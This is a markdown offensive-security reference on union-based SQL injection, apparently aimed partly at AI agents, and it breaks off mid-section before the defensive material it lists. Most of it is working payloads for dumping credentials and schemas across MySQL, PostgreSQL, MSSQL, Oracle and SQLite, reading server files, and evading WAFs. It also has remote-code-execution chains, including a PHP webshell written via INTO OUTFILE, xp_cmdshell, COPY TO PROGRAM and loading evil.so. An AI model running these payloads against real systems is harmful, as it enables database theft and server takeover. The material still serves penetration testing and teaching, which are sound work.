<p>
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CRITICAL</span>&nbsp;
<span style="background:#f57c00;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CWE-89</span>&nbsp;
<span style="background:#7b1fa2;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CAPEC-66</span>&nbsp;
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CVSS 9.8</span>&nbsp;
<span style="background:#1565c0;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">OWASP A05:2025</span>
</p>

# Union-Based SQL Injection

**CAT-01 > SQL Injection > Union-Based**

---

## Table of Contents

1. [Overview](#overview)
2. [Understanding From Zero](#understanding-from-zero)
3. [Attack Surface Identification](#attack-surface-identification)
4. [How It Works](#how-it-works)
5. [Detection and Validation](#detection-and-validation)
6. [Beginner Lab Walkthrough](#beginner-lab-walkthrough)
7. [Techniques](#techniques)
8. [Tactics (MITRE ATT&CK)](#tactics-mitre-attck)
9. [Tools](#tools)
10. [Payload Crafting](#payload-crafting)
11. [Exploitation](#exploitation)
12. [Post-Exploitation](#post-exploitation)
13. [Detection Evasion](#detection-evasion)
14. [Variations and Edge Cases](#variations-and-edge-cases)
15. [Modern Stack Specifics](#modern-stack-specifics)
16. [Real-World Examples](#real-world-examples)
17. [Skill Progression Path](#skill-progression-path)
18. [Defensive Countermeasures](#defensive-countermeasures)
19. [References](#references)
20. [AI Agent Metadata](#ai-agent-metadata)

---

## Overview

Union-based SQL injection is a data exfiltration technique where the attacker appends a `UNION SELECT` clause to the application's original SQL query, fusing an attacker-controlled SELECT statement with the legitimate one so that the combined result set flows through the application's normal output channel. The SQL `UNION` operator merges the rows returned by two or more SELECT statements into a single result set. By injecting a second SELECT that targets arbitrary tables -- tables the application was never designed to expose -- the attacker forces the database to return those rows alongside the original query's data. The application then renders both sets of data through its normal display logic, completely unaware that the second set was never part of the intended query. The attacker reads secrets directly from the page output: credentials, tokens, PII, schema metadata, configuration values, or any other data accessible to the database user.

The technique rests on one core requirement: the application must render query results back to the user. Unlike blind SQLi (where the attacker infers data from behavioral differences one bit at a time) or error-based SQLi (where data leaks through error messages), union-based extraction provides the full result set in a single response. This makes it the fastest in-band extraction method: an entire table can be dumped in a handful of requests using aggregation functions like `GROUP_CONCAT()`, `STRING_AGG()`, or `LISTAGG()`, compared to thousands of requests required by blind techniques. The speed advantage is measured in orders of magnitude -- a full user table that takes hours to extract via boolean-blind can be dumped in seconds via UNION.

Two hard constraints govern UNION injection. First, the attacker's injected SELECT must return exactly the same number of columns as the original query. A column count mismatch produces an immediate database error: "All queries combined using a UNION, INTERSECT or EXCEPT operator must have an equal number of expressions in their target lists." The attacker determines the column count through `ORDER BY` probing or iterative `UNION SELECT NULL` payloads before crafting the final extraction query. Second, the data types in each column position must be compatible between the original and injected queries. NULL values are universally type-compatible across all databases, so the attacker uses NULL placeholders initially, then replaces specific positions with string markers to identify which columns accept text and render on the page.

Once the column count and injectable text positions are known, the methodology proceeds through a deterministic sequence: fingerprint the database engine (MySQL, PostgreSQL, MSSQL, Oracle, SQLite), enumerate the schema via system catalog tables (`information_schema`, `all_tables`, `sqlite_master`), identify target tables and columns containing sensitive data, and extract the data through the UNION channel. Advanced operators use aggregation functions to collapse all rows into a single output value (the Dump In One Shot technique) and can escalate from data extraction to file system read/write to remote code execution depending on the database engine and privilege level.

Union-based SQLi is classified under CWE-89 (Improper Neutralization of Special Elements used in an SQL Command) and mapped to CAPEC-66 (SQL Injection). OWASP classifies it under A03:2021 (Injection) and A05:2025 (Security Misconfiguration when verbose errors assist exploitation). CVSS base scores for exploitable union-based SQLi consistently reach 9.8 Critical when the injection is unauthenticated, as demonstrated by CVE-2024-2879 (LayerSlider, 9.8), CVE-2024-27956 (WP-Automatic, 9.8), CVE-2022-0739 (BookingPress, 9.8), and CVE-2022-28346 (Django, 9.8). Academic research from the Georgia Institute of Technology found that UNION-based extraction accounts for approximately 20-25% of all SQL injection vulnerabilities in studied datasets and is the primary technique used for data exfiltration as opposed to authentication bypass.

---

## Understanding From Zero

### Analogy

Imagine a corporate assistant who compiles a printed report every quarter. The boss asks for the Q3 sales figures, and the assistant queries the database, prints the results, staples the pages, and delivers the report. Now imagine an attacker slips an extra page into the stack before it reaches the boss -- a page listing every employee's salary, pulled from the payroll database. The boss reads through the entire report without realizing the extra page came from a completely different source. The report format is the same, the paper is the same, and nothing about the delivery mechanism flagged the addition.

`UNION SELECT` works exactly the same way. The application runs its normal query and gets the Q3 sales rows. The attacker's injected `UNION SELECT username, password FROM users` adds rows from the users table. The database engine merges both result sets into one. The application renders all the rows through its standard template, never distinguishing between legitimate data and injected data. The attacker reads the extra rows directly from the page.

### Vulnerable Code

```php
// PHP: user input concatenated directly into query
$category = $_GET['category'];
$query = "SELECT name, description FROM products WHERE category = '" . $category . "'";
$result = mysqli_query($conn, $query);
while ($row = mysqli_fetch_assoc($result)) {
    echo "<tr><td>" . $row['name'] . "</td><td>" . $row['description'] . "</td></tr>";
}
```

### What the Attacker Submits

```
GET /products?category=' UNION SELECT username, password FROM users--
```

### What the Database Executes

```sql
SELECT name, description FROM products WHERE category = '' UNION SELECT username, password FROM users--'
```

The original query returns zero products (empty category). The UNION SELECT returns every row from the `users` table. The application iterates over the combined result set and renders `username` in the "name" column and `password` in the "description" column. The attacker reads the credentials directly from the HTML table.

### Why It Works

The SQL `UNION` operator is a legitimate language feature designed to combine results from multiple SELECT statements. The database engine does not distinguish between a UNION written by a developer and one injected by an attacker -- it simply merges the result sets. As long as the column count matches and the data types are compatible, the UNION executes without error. The application code, which expects a result set of name/description pairs, receives a result set of username/password pairs and renders them identically.

### Column Count Matching Requirement

The UNION operator requires that both SELECT statements produce the same number of columns. If the original query selects 3 columns and the attacker injects `UNION SELECT 1,2`, the database returns an error. The attacker must first determine the column count, then pad their injection with the correct number of values.

### Concrete Impacts

| Impact | How Union-Based SQLi Achieves It |
|--------|----------------------------------|
| **Full database extraction** | UNION SELECT pulls credentials, PII, financial records, tokens -- entire tables per request with GROUP_CONCAT |
| **Schema discovery** | Querying information_schema/all_tables/sqlite_master reveals all tables, columns, data types |
| **Authentication bypass** | Extract admin password hashes, API keys, or session tokens; or inject fabricated credential rows |
| **Remote code execution** | MySQL: UNION SELECT INTO OUTFILE writes webshells; MSSQL: chain to xp_cmdshell; PostgreSQL: COPY TO PROGRAM |
| **File system read** | MySQL LOAD_FILE(), PostgreSQL pg_read_file(), Oracle HTTPURITYPE/UTL_FILE read server files |
| **Privilege escalation** | Extract DB admin credentials, encryption keys, or tokens stored in the database |

---

## Attack Surface Identification

### Where to Look

Union-based SQLi requires that query results are reflected in the response. Target any parameter whose value flows into a SELECT query that renders data on the page.

| Injection Point | Example | Priority |
|-----------------|---------|----------|
| **GET query parameters** | `/products?category=electronics&sort=name` | Highest -- most common, easiest to test |
| **URL path segments** | `/api/v1/users/123` | High -- numeric IDs often unsanitized |
| **POST body fields** | `{"search": "term", "filter": "active"}` | High -- especially JSON APIs |
| **Cookie values** | `Cookie: user_id=5; session_prefs=default` | Medium -- less common but overlooked |
| **HTTP headers** | `X-Forwarded-For`, `Referer`, `User-Agent` | Medium -- logged to DB and queried back |
| **REST API filters** | `/api/products?filter[category]=1&sort=price` | High -- ORM filter passthrough |
| **GraphQL variables** | `{"variables": {"userId": "5"}}` | Medium -- resolvers may use raw SQL |
| **Hidden form fields** | `<input type="hidden" name="product_id" value="42">` | Medium |
| **Multi-select parameters** | `?tags=1,2,3` used in `WHERE id IN (...)` | High -- comma-delimited injection |

### Indicators the Application Is Vulnerable to UNION

1. **Data tables or lists rendered from query results** -- product listings, search results, user directories, report tables
2. **Numeric or string parameters that modify the displayed data** -- category filters, sort columns, search terms
3. **Error messages mentioning SQL syntax** -- confirms injection point exists; test UNION next
4. **Column count can be determined** -- ORDER BY N succeeds up to a point, then errors
5. **NULL injection changes response** -- `' UNION SELECT NULL,NULL--` produces a different response than a syntax error

### What Disqualifies UNION-Based (Use Another Technique Instead)

- Application returns no visible data from the query (blind techniques needed)
- Application displays only a boolean result (boolean-blind)
- Application returns consistent response regardless of query results (time-based blind)
- WAF aggressively blocks UNION keyword after all bypass attempts exhausted (stacked queries, error-based, or OOB)

---

## How It Works

```mermaid
flowchart TD
    A["<b>Phase 1: Detect</b><br/>Inject ' or \" to confirm SQLi point"] --> B["<b>Phase 2: Count Columns</b><br/>ORDER BY N / UNION SELECT NULL,..."]
    B --> C["<b>Phase 3: Find Text Columns</b><br/>Replace NULL with 'marker' per position"]
    C --> D["<b>Phase 4: Fingerprint DB</b><br/>@@version / version() / BANNER"]
    D --> E["<b>Phase 5: Enumerate Schema</b><br/>information_schema / all_tables / sqlite_master"]
    E --> F["<b>Phase 6: Extract Data</b><br/>UNION SELECT col1,col2 FROM target"]
    F --> G["<b>Phase 7: Escalate</b><br/>File read/write, RCE chains, DIOS"]

    style A fill:#ef5350,color:#fff
    style B fill:#ff7043,color:#fff
    style C fill:#ffa726,color:#fff
    style D fill:#66bb6a,color:#fff
    style E fill:#42a5f5,color:#fff
    style F fill:#7e57c2,color:#fff
    style G fill:#d32f2f,color:#fff
```

**Phase 1 -- Detect Injection Point.** Inject standard SQL metacharacters (`'`, `"`, `;`, `--`, `#`) into each parameter. Observe whether the response changes: an error message, different content, or altered behavior confirms that user input reaches a SQL query without sanitization.

**Phase 2 -- Count Columns.** Two methods: (a) `ORDER BY N` -- increment N from 1 until the database errors with "column N out of range"; the last successful N is the column count. (b) `UNION SELECT NULL,...` -- add NULLs until the query succeeds; the number of NULLs that works is the column count. ORDER BY is faster (binary search possible), while UNION SELECT NULL gives immediate confirmation.

**Phase 3 -- Find Text Columns.** Replace each NULL with a string literal (`'a'`) one position at a time. If the page renders the string, that column is injectable and visible. If a type conversion error appears, that column is numeric. Identify all text-compatible positions.

**Phase 4 -- Fingerprint the Database.** Inject version-detection queries through a confirmed text column: `@@version` (MySQL/MSSQL), `version()` (PostgreSQL), `BANNER FROM v$version` (Oracle), `sqlite_version()` (SQLite). The version determines which system catalog tables and aggregation functions to use.

**Phase 5 -- Enumerate Schema.** Query the system catalog to discover databases, tables, and columns. MySQL/PostgreSQL/MSSQL use `information_schema`. Oracle uses `all_tables` and `all_tab_columns`. SQLite uses `sqlite_master`. Use aggregation (GROUP_CONCAT, STRING_AGG, LISTAGG) to pull all names in a single request.

**Phase 6 -- Extract Data.** Craft the final UNION SELECT targeting the discovered table and columns. Use aggregation to dump multiple rows in one request. Use LIMIT/OFFSET or ROWNUM for pagination when aggregation output is truncated.

**Phase 7 -- Escalate.** Depending on database privileges: read files from the server filesystem, write webshells via INTO OUTFILE or COPY TO, execute OS commands via xp_cmdshell or COPY TO PROGRAM, or use DIOS to dump the entire schema in one shot.

---

## Detection and Validation

### Quick Confirmation Test

```
# Step 1: Confirm injection with a single quote
/products?category=test'

# Step 2: Fix the query to confirm control
/products?category=test' AND '1'='1

# Step 3: Try ORDER BY to count columns
/products?category=test' ORDER BY 1--
/products?category=test' ORDER BY 5--
/products?category=test' ORDER BY 3--

# Step 4: Confirm UNION works
/products?category=test' UNION SELECT NULL,NULL,NULL--

# Step 5: Identify text column
/products?category=test' UNION SELECT 'INJECTED',NULL,NULL--
```

### Observable Indicators

| Signal | Meaning |
|--------|---------|
| Page renders "INJECTED" string | Column 1 is a visible text column -- UNION confirmed |
| Page shows extra rows in a data table | UNION rows merged into output |
| Response length changes significantly with NULL count | Column count matched; application processing UNION results |
| Error: "number of expressions must match" | Column count wrong; adjust NULL count |
| Error: "Conversion failed ... varchar to int" | Column is numeric; use NULL in that position, string elsewhere |
| Content disappears entirely | UNION may have succeeded but application only shows first row; use impossible WHERE on original query |

### Force Original Query to Return Nothing

Suppress the application's real data so only injected rows appear:

```sql
-- Numeric parameter: use impossible value
-1 UNION SELECT username,password,NULL FROM users--
99999 UNION SELECT username,password,NULL FROM users--

-- String parameter: use impossible condition
' AND 1=2 UNION SELECT username,password,NULL FROM users--
```

---

## Beginner Lab Walkthrough

### PortSwigger Lab: SQL injection UNION attack, determining the number of columns returned by the query

**Difficulty:** PRACTITIONER
**URL:** `https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns`

**Objective:** Determine the number of columns returned by the query and perform a UNION attack that returns an additional row containing null values.

**Step 1: Identify the injection point.**

Navigate to the lab application. Click on a product category (e.g., "Gifts"). Observe the URL:

```
https://LAB-ID.web-security-academy.net/filter?category=Gifts
```

The `category` parameter drives a SQL query that populates the product listing.

**Step 2: Confirm injection.**

Append a single quote to the parameter:

```
/filter?category=Gifts'
```

The application returns an error or blank page, confirming the input reaches a SQL query.

**Step 3: Determine column count with ORDER BY.**

Try progressively higher ORDER BY values:

```
/filter?category=Gifts'+ORDER+BY+1--     (page loads normally)
/filter?category=Gifts'+ORDER+BY+2--     (page loads normally)
/filter?category=Gifts'+ORDER+BY+3--     (page loads normally)
/filter?category=Gifts'+ORDER+BY+4--     (error -- column 4 does not exist)
```

The query returns 3 columns.

**Step 4: Confirm with UNION SELECT NULL.**

```
/filter?category=Gifts'+UNION+SELECT+NULL,NULL,NULL--
```

The page loads without error and may show an additional empty row in the product listing. This confirms 3 columns and a working UNION injection.

**Step 5: Solve the lab.**

The lab requires a UNION attack returning null values. The payload from Step 4 solves it:

```
'+UNION+SELECT+NULL,NULL,NULL--
```

**What you learned:** The foundational technique for every UNION attack -- determining column count. This step is mandatory before any data extraction.

---

## Techniques

### Level 0: Understanding the UNION Operator

The SQL `UNION` operator combines two SELECT statements into one result set. Every database engine supports it with the same core constraint: both SELECTs must produce the same number of columns with compatible data types.

```sql
-- Legitimate UNION query
SELECT name, price FROM products WHERE category = 'electronics'
UNION
SELECT name, price FROM products WHERE category = 'clothing'
```

Two variants exist:

| Variant | Behavior | Use in Injection |
|---------|----------|------------------|
| `UNION` | Removes duplicate rows (implicit DISTINCT) | May silently drop injected rows matching existing data |
| `UNION ALL` | Keeps all rows including duplicates | **Preferred for injection** -- no deduplication overhead, no risk of silent data loss |

Always use `UNION ALL SELECT` unless a specific scenario requires `UNION SELECT`. OWASP explicitly notes: "The keyword ALL is necessary to get around queries that use the keyword DISTINCT."

### Level 1: Column Count Determination

**ORDER BY Method (all databases):**

Inject `ORDER BY N` with incrementing N. The last successful value equals the column count. Binary search is possible for high column counts.

```sql
-- [L1-01] Increment until error
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--   -- success: at least 3 columns
' ORDER BY 4--   -- error: "ORDER BY position 4 is out of range" -> 3 columns
```

**UNION SELECT NULL Method (all databases):**

Add NULLs until the query succeeds. NULL is universally type-compatible.

```sql
-- [L1-02] Increment NULLs until success
' UNION SELECT NULL--                    -- error (not 1 column)
' UNION SELECT NULL,NULL--               -- error (not 2 columns)
' UNION SELECT NULL,NULL,NULL--          -- success -> 3 columns
```

**Oracle requires FROM DUAL:**

```sql
-- [L1-03] Oracle column count
' UNION SELECT NULL FROM DUAL--
' UNION SELECT NULL,NULL FROM DUAL--
' UNION SELECT NULL,NULL,NULL FROM DUAL--
```

**GROUP BY Method (alternative):**

```sql
-- [L1-04] GROUP BY behaves identically to ORDER BY for column counting
' GROUP BY 1--
' GROUP BY 2--
' GROUP BY 3--
```

**MySQL LIMIT INTO Method:**

```sql
-- [L1-05] MySQL-specific: error message reveals column count
1' LIMIT 1,1 INTO @--+
1' LIMIT 1,1 INTO @,@--+
1' LIMIT 1,1 INTO @,@,@--+
```

**MySQL Bulk ORDER BY (fast single-request test):**

```sql
-- [L1-06] One request to find approximate range
' ORDER BY 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20--
-- Remove from end until success
```

**Text Column Identification:**

```sql
-- [L1-07] Replace each NULL with a string marker
' UNION SELECT 'a',NULL,NULL--    -- if 'a' renders: column 1 is text
' UNION SELECT NULL,'a',NULL--    -- if 'a' renders: column 2 is text
' UNION SELECT NULL,NULL,'a'--    -- type error: column 3 is numeric
```

### Level 2: Schema Enumeration Across Databases

Once the column count, text positions, and database engine are known, enumerate the schema using system catalog tables.

**Database Fingerprinting:**

```sql
-- [L2-01] MySQL / MSSQL
' UNION SELECT @@version,NULL,NULL--

-- [L2-02] PostgreSQL
' UNION SELECT version(),NULL,NULL--

-- [L2-03] Oracle
' UNION SELECT banner,NULL,NULL FROM v$version WHERE ROWNUM=1--

-- [L2-04] SQLite
' UNION SELECT sqlite_version(),NULL,NULL--
```

**MySQL Schema Enumeration:**

```sql
-- [L2-05] List all databases
' UNION SELECT GROUP_CONCAT(schema_name),NULL,NULL FROM information_schema.schemata--

-- [L2-06] List tables in current database
' UNION SELECT GROUP_CONCAT(table_name),NULL,NULL FROM information_schema.tables WHERE table_schema=database()--

-- [L2-07] List columns in a specific table
' UNION SELECT GROUP_CONCAT(column_name),NULL,NULL FROM information_schema.columns WHERE table_name='users'--

-- [L2-08] Extract data
' UNION SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a),NULL,NULL FROM users--
```

**PostgreSQL Schema Enumeration:**

```sql
-- [L2-09] List databases
' UNION SELECT STRING_AGG(datname,','),NULL,NULL FROM pg_database--

-- [L2-10] List tables
' UNION SELECT STRING_AGG(table_name,','),NULL,NULL FROM information_schema.tables WHERE table_schema='public'--

-- [L2-11] List columns
' UNION SELECT STRING_AGG(column_name,','),NULL,NULL FROM information_schema.columns WHERE table_name='users'--

-- [L2-12] Extract data
' UNION SELECT STRING_AGG(username||':'||password, E'\n'),NULL,NULL FROM users--
```

**MSSQL Schema Enumeration:**

```sql
-- [L2-13] List databases
' UNION SELECT STRING_AGG(name,','),NULL,NULL FROM master.sys.databases--

-- [L2-14] List tables
' UNION SELECT STRING_AGG(name,','),NULL,NULL FROM sysobjects WHERE xtype='U'--

-- [L2-15] List columns
' UNION SELECT STRING_AGG(name,','),NULL,NULL FROM syscolumns WHERE id=OBJECT_ID('users')--

-- [L2-16] Extract data (FOR XML PATH for pre-2017)
' UNION SELECT STUFF((SELECT ','+username+':'+password FROM users FOR XML PATH('')),1,1,''),NULL,NULL--
```

**Oracle Schema Enumeration:**

```sql
-- [L2-17] List tables
' UNION SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name),NULL,NULL FROM all_tables WHERE owner='TARGETSCHEMA'--

-- [L2-18] List columns
' UNION SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_name),NULL,NULL FROM all_tab_columns WHERE table_name='USERS'--

-- [L2-19] Extract data
' UNION SELECT username||':'||password,NULL,NULL FROM users WHERE ROWNUM=1--
```

**SQLite Schema Enumeration:**

```sql
-- [L2-20] List tables (from sqlite_master)
' UNION SELECT group_concat(tbl_name),NULL,NULL FROM sqlite_master WHERE type='table'--

-- [L2-21] Get table schema (reveals column names)
' UNION SELECT sql,NULL,NULL FROM sqlite_master WHERE tbl_name='users'--

-- [L2-22] Column names via PRAGMA
' UNION SELECT group_concat(name),NULL,NULL FROM pragma_table_info('users')--

-- [L2-23] Extract data
' UNION SELECT group_concat(username||':'||password,char(10)),NULL,NULL FROM users--
```

### Level 3: Multi-Value Aggregation and File Read

**GROUP_CONCAT (MySQL) -- Collapse All Rows Into One:**

```sql
-- [L3-01] All credentials in one response
' UNION SELECT GROUP_CONCAT(username,0x7c,password SEPARATOR 0x0a),NULL FROM users--

-- [L3-02] With hex separators (no quotes needed for WAF bypass)
' UNION SELECT GROUP_CONCAT(0x7c,username,0x3a,password,0x7c),NULL FROM users--
```

**STRING_AGG (PostgreSQL 9.0+, MSSQL 2017+):**

```sql
-- [L3-03] PostgreSQL
' UNION SELECT STRING_AGG(username||':'||password, E'\n'),NULL FROM users--

-- [L3-04] MSSQL 2017+
' UNION SELECT STRING_AGG(username+':'+password,CHAR(10)),NULL FROM users--
```

**LISTAGG (Oracle 11g R2+):**

```sql
-- [L3-05] Oracle
' UNION SELECT LISTAGG(username||':'||password,CHR(10)) WITHIN GROUP (ORDER BY username),NULL FROM users--
```

**FOR XML PATH (MSSQL all versions):**

```sql
-- [L3-06] Pre-2017 MSSQL aggregation
' UNION SELECT STUFF((SELECT ','+username+':'+password FROM users FOR XML PATH('')),1,1,''),NULL--
```

**File Read via UNION:**

```sql
-- [L3-07] MySQL: read /etc/passwd
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL--

-- [L3-08] MySQL: base64-encoded file content
' UNION SELECT TO_BASE64(LOAD_FILE('/var/www/html/config.php')),NULL--

-- [L3-09] PostgreSQL: pg_read_file (superuser)
' UNION SELECT pg_read_file('/etc/passwd'),NULL--

-- [L3-10] Oracle: HTTPURITYPE file read
' UNION SELECT HTTPURITYPE('file:///etc/passwd').getclob(),NULL FROM DUAL--

-- [L3-11] MSSQL: OPENROWSET bulk file read
' UNION SELECT (SELECT x FROM OPENROWSET(BULK 'C:\Windows\win.ini',SINGLE_CLOB) R(x)),NULL--
```

### Level 4: Advanced Techniques

#### DIOS -- Dump In One Shot

DIOS extracts maximum data in a single HTTP request using aggregation functions to concatenate all databases, tables, columns, and data into one output field. The goal: the entire schema in one payload.

**MySQL DIOS -- Full Schema Dump:**

```sql
-- [L4-01] All tables and columns in current database
' UNION SELECT 1,(SELECT GROUP_CONCAT(
    CONCAT_WS('::',table_schema,table_name,column_name) SEPARATOR '<br>'
  ) FROM information_schema.columns WHERE table_schema!=0x696E666F726D6174696F6E5F736368656D61),3--
```

**MySQL DIOS -- SecurityIdiots Classic (Variable Accumulation, Bypasses GROUP_CONCAT 1024-byte Limit):**

```sql
-- [L4-02] Phase 1: full schema dump via variable concatenation
' UNION SELECT 1,(SELECT (@x) FROM (SELECT (@x:=0x00),(@NR:=0),(SELECT (0) FROM (information_schema.COLUMNS) WHERE (TABLE_SCHEMA!=0x696e666f726d6174696f6e5f736368656d61) AND (0x00) IN (@x:=CONCAT(@x,LPAD(@NR:=@NR+1,2,0x30),0x3a20,TABLE_SCHEMA,0x2e,TABLE_NAME,0x2e,COLUMN_NAME,0x3c62723e))))x),3--

-- [L4-03] Phase 2: data dump from specific table
' UNION SELECT 1,(SELECT (@x) FROM (SELECT (@x:=0x00),(SELECT (0) FROM (users) WHERE (0x00) IN (@x:=CONCAT(@x,0x3c62723e,id,0x3a,username,0x3a,password))))x),3--
```

**MySQL DIOS -- JSON Format (MySQL 5.7+):**

```sql
-- [L4-04] JSON-formatted schema dump
' UNION SELECT 1,(SELECT JSON_ARRAYAGG(
    JSON_OBJECT('schema',table_schema,'table',table_name,'column',column_name)
  ) FROM information_schema.columns WHERE table_schema=database()),3--
```

**PostgreSQL DIOS:**

```sql
-- [L4-05] Full schema via STRING_AGG
' UNION SELECT NULL,(SELECT STRING_AGG(
    table_schema||'.'||table_name||'.'||column_name, E'\n'
  ) FROM information_schema.columns WHERE table_schema NOT IN ('pg_catalog','information_schema')),NULL--
```

**MSSQL DIOS -- FOR XML PATH:**

```sql
-- [L4-06] Full schema via FOR XML PATH
' UNION SELECT NULL,(SELECT STUFF((
    SELECT CHAR(10)+TABLE_SCHEMA+'.'+TABLE_NAME+'.'+COLUMN_NAME
    FROM INFORMATION_SCHEMA.COLUMNS
    FOR XML PATH('')
  ),1,1,'')),NULL--
```

**Oracle DIOS -- LISTAGG:**

```sql
-- [L4-07] Full schema via LISTAGG
' UNION SELECT NULL,(SELECT LISTAGG(owner||'.'||table_name||'.'||column_name,CHR(10))
   WITHIN GROUP(ORDER BY owner,table_name)
   FROM all_tab_columns WHERE owner NOT IN ('SYS','SYSTEM','MDSYS','CTXSYS','XDB')),NULL FROM DUAL--
```

**Oracle DIOS -- XMLAGG (No Length Limit, Works on Older Versions):**

```sql
-- [L4-08] XMLAGG-based DIOS for large datasets
' UNION SELECT NULL,(SELECT RTRIM(
    XMLAGG(
      XMLELEMENT(e,owner||'.'||table_name||'.'||column_name||CHR(10)).EXTRACT('//text()')
    ).GetClobVal(),CHR(10)
  ) FROM all_tab_columns WHERE owner NOT IN ('SYS','SYSTEM')),NULL FROM DUAL--
```

**SQLite DIOS:**

```sql
-- [L4-09] Full CREATE TABLE statements (reveals all columns)
' UNION SELECT 1,(SELECT GROUP_CONCAT(sql,CHAR(10)||CHAR(10)) FROM sqlite_master WHERE type='table'),3--
```

**DIOS Decision Matrix:**

| Database | Primary Function | Alternative | Max Output | Pagination |
|----------|-----------------|-------------|------------|------------|
| MySQL | GROUP_CONCAT | Variable accumulation | 1024 bytes default (adjustable) | LIMIT/OFFSET |
| PostgreSQL | STRING_AGG | ARRAY_TO_STRING+ARRAY_AGG | No hard limit | LIMIT/OFFSET |
| MSSQL | FOR XML PATH | STRING_AGG (2017+) | 2GB (XML) | TOP/OFFSET-FETCH |
| Oracle | LISTAGG | XMLAGG (CLOB, unlimited) | 4000 chars (LISTAGG) | ROWNUM/OFFSET-FETCH |
| SQLite | GROUP_CONCAT | JSON_GROUP_ARRAY (3.38+) | 1M bytes default | LIMIT/OFFSET |

#### Comma-Free UNION

When commas are blocked by a WAF, use CROSS JOIN to construct multi-column SELECTs without any commas.

```sql
-- [L4-10] Standard (blocked by WAF):
' UNION SELECT 1,2,3--

-- [L4-11] Comma-free via JOIN (2 columns):
' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b--

-- [L4-12] Comma-free via JOIN (3 columns):
' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c--

-- [L4-13] Comma-free with data extraction:
' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())b JOIN (SELECT 3)c--

-- [L4-14] Comma-free LIMIT (replace LIMIT 0,1):
' UNION SELECT username FROM users LIMIT 1 OFFSET 0--

-- [L4-15] Comma-free SUBSTRING (replace SUBSTRING(col,1,1)):
SUBSTRING(col FROM 1 FOR 1)
MID(col FROM 1 FOR 1)
```

The JOIN technique generates each column as a separate subquery aliased to a letter, then UNION SELECT * across all of them. No commas appear in the payload.

#### Column-Name-Free Extraction

When `information_schema` is blocked or column names cannot be discovered, extract data by ordinal position.

**MySQL -- Self-JOIN Error Method (Discovers Column Names):**

```sql
-- [L4-16] Each error reveals the next column name
' UNION SELECT * FROM (SELECT * FROM users JOIN users b)a--
-- Error: "Duplicate column name 'id'"
' UNION SELECT * FROM (SELECT * FROM users JOIN users b USING(id))a--
-- Error: "Duplicate column name 'username'"
' UNION SELECT * FROM (SELECT * FROM users JOIN users b USING(id,username))a--
-- Error: "Duplicate column name 'password'"
-- Continue until all columns are discovered
```

**MySQL -- Backtick Positional Reference:**

```sql
-- [L4-17] Reference columns by number (no names needed)
SELECT `1` FROM (SELECT 1,2,3,4 UNION SELECT * FROM users)x LIMIT 1,1
-- `1` = first column, `2` = second column, etc.

-- [L4-18] Practical extraction
' UNION SELECT 1,(SELECT CONCAT(`3`,0x3a,`4`) FROM (SELECT 1,2,3,4,5,6 UNION SELECT * FROM users)a LIMIT 1,1),3--
```

**MySQL -- F.N Positional Reference:**

```sql
-- [L4-19] Direct column position reference
-1 UNION SELECT 0, 0, 0, F.3 FROM (SELECT 1, 2, 3 UNION SELECT * FROM demo)F--
```

**UNION to RCE Per Database:**

```sql
-- [L4-20] MySQL: write webshell
' UNION SELECT '<?php system($_GET["c"]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'--

-- [L4-21] MSSQL: enable and run xp_cmdshell (requires stacked queries)
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami';--

-- [L4-22] PostgreSQL: COPY TO PROGRAM (superuser, PG >= 9.3)
'; COPY (SELECT '') TO PROGRAM 'id > /tmp/output';--

-- [L4-23] Oracle: DBMS_SCHEDULER
'; BEGIN DBMS_SCHEDULER.CREATE_JOB(job_name=>'cmd',job_type=>'EXECUTABLE',job_action=>'/bin/bash',number_of_arguments=>2,auto_drop=>TRUE); END;--

-- [L4-24] SQLite: load_extension
' UNION SELECT 1,load_extension('/path/to/evil.so','init'),3--
```

### Level 5: Cutting-Edge Techniques

**Routed SQL Injection (UNION Inside Subquery for Second-Order):**

When the application uses the result of the first query as input to a second query, the UNION payload itself must contain a hex-encoded inner payload.

```sql
-- [L5-01] Outer UNION injects hex-encoded inner UNION
-1' UNION SELECT 0x2d312720756e696f6e2073656c656374206c6f67696e2c70617373776f72642066726f6d2075736572732d2d2061 -- a
-- Hex decodes to: -1' union select login,password from users-- a
-- The application takes the UNION result and passes it to a second query
-- The hex-decoded inner payload executes in the second query context
```

**JSON-Based WAF Bypass (Claroty Team82, 2022):**

JSON functions create tautologies invisible to WAFs that do not parse JSON within SQL context. Bypassed Palo Alto, AWS WAF, Cloudflare, F5, and Imperva before patches.

```sql
-- [L5-02] MySQL JSON tautology + UNION
' OR JSON_EXTRACT('{"a":1}','$.a')=1 UNION SELECT 1,2,3 --

-- [L5-03] PostgreSQL JSONB operator + UNION
' OR '{"a":1}'::jsonb @> '{"a":1}'::jsonb UNION SELECT NULL,NULL,NULL --

-- [L5-04] MSSQL ISJSON tautology + UNION
' OR ISJSON('{"a":1}')=1 UNION SELECT 1,2,3 --

-- [L5-05] SQLite json_extract + UNION
' OR json_extract('{"a":1}','$.a')=1 UNION SELECT 1,2,3 --
```

**Genetic Algorithm WAF Mutation:**

Researchers applied genetic algorithms to automatically mutate UNION payloads until they bypass specific WAFs. Starting from a blocked payload, the algorithm mutates encoding, case, whitespace, and comments, tests against the WAF, selects surviving mutations, breeds them, and converges on a bypassing variant. Practical approximation via sqlmap tamper chaining:

```bash
# [L5-06] Automated mutation via tamper scripts
sqlmap -u "http://target/?id=1" \
  --tamper=randomcase,space2comment,between,charencode \
  --technique=U
```

**Protocol-Level Smuggling:**

```
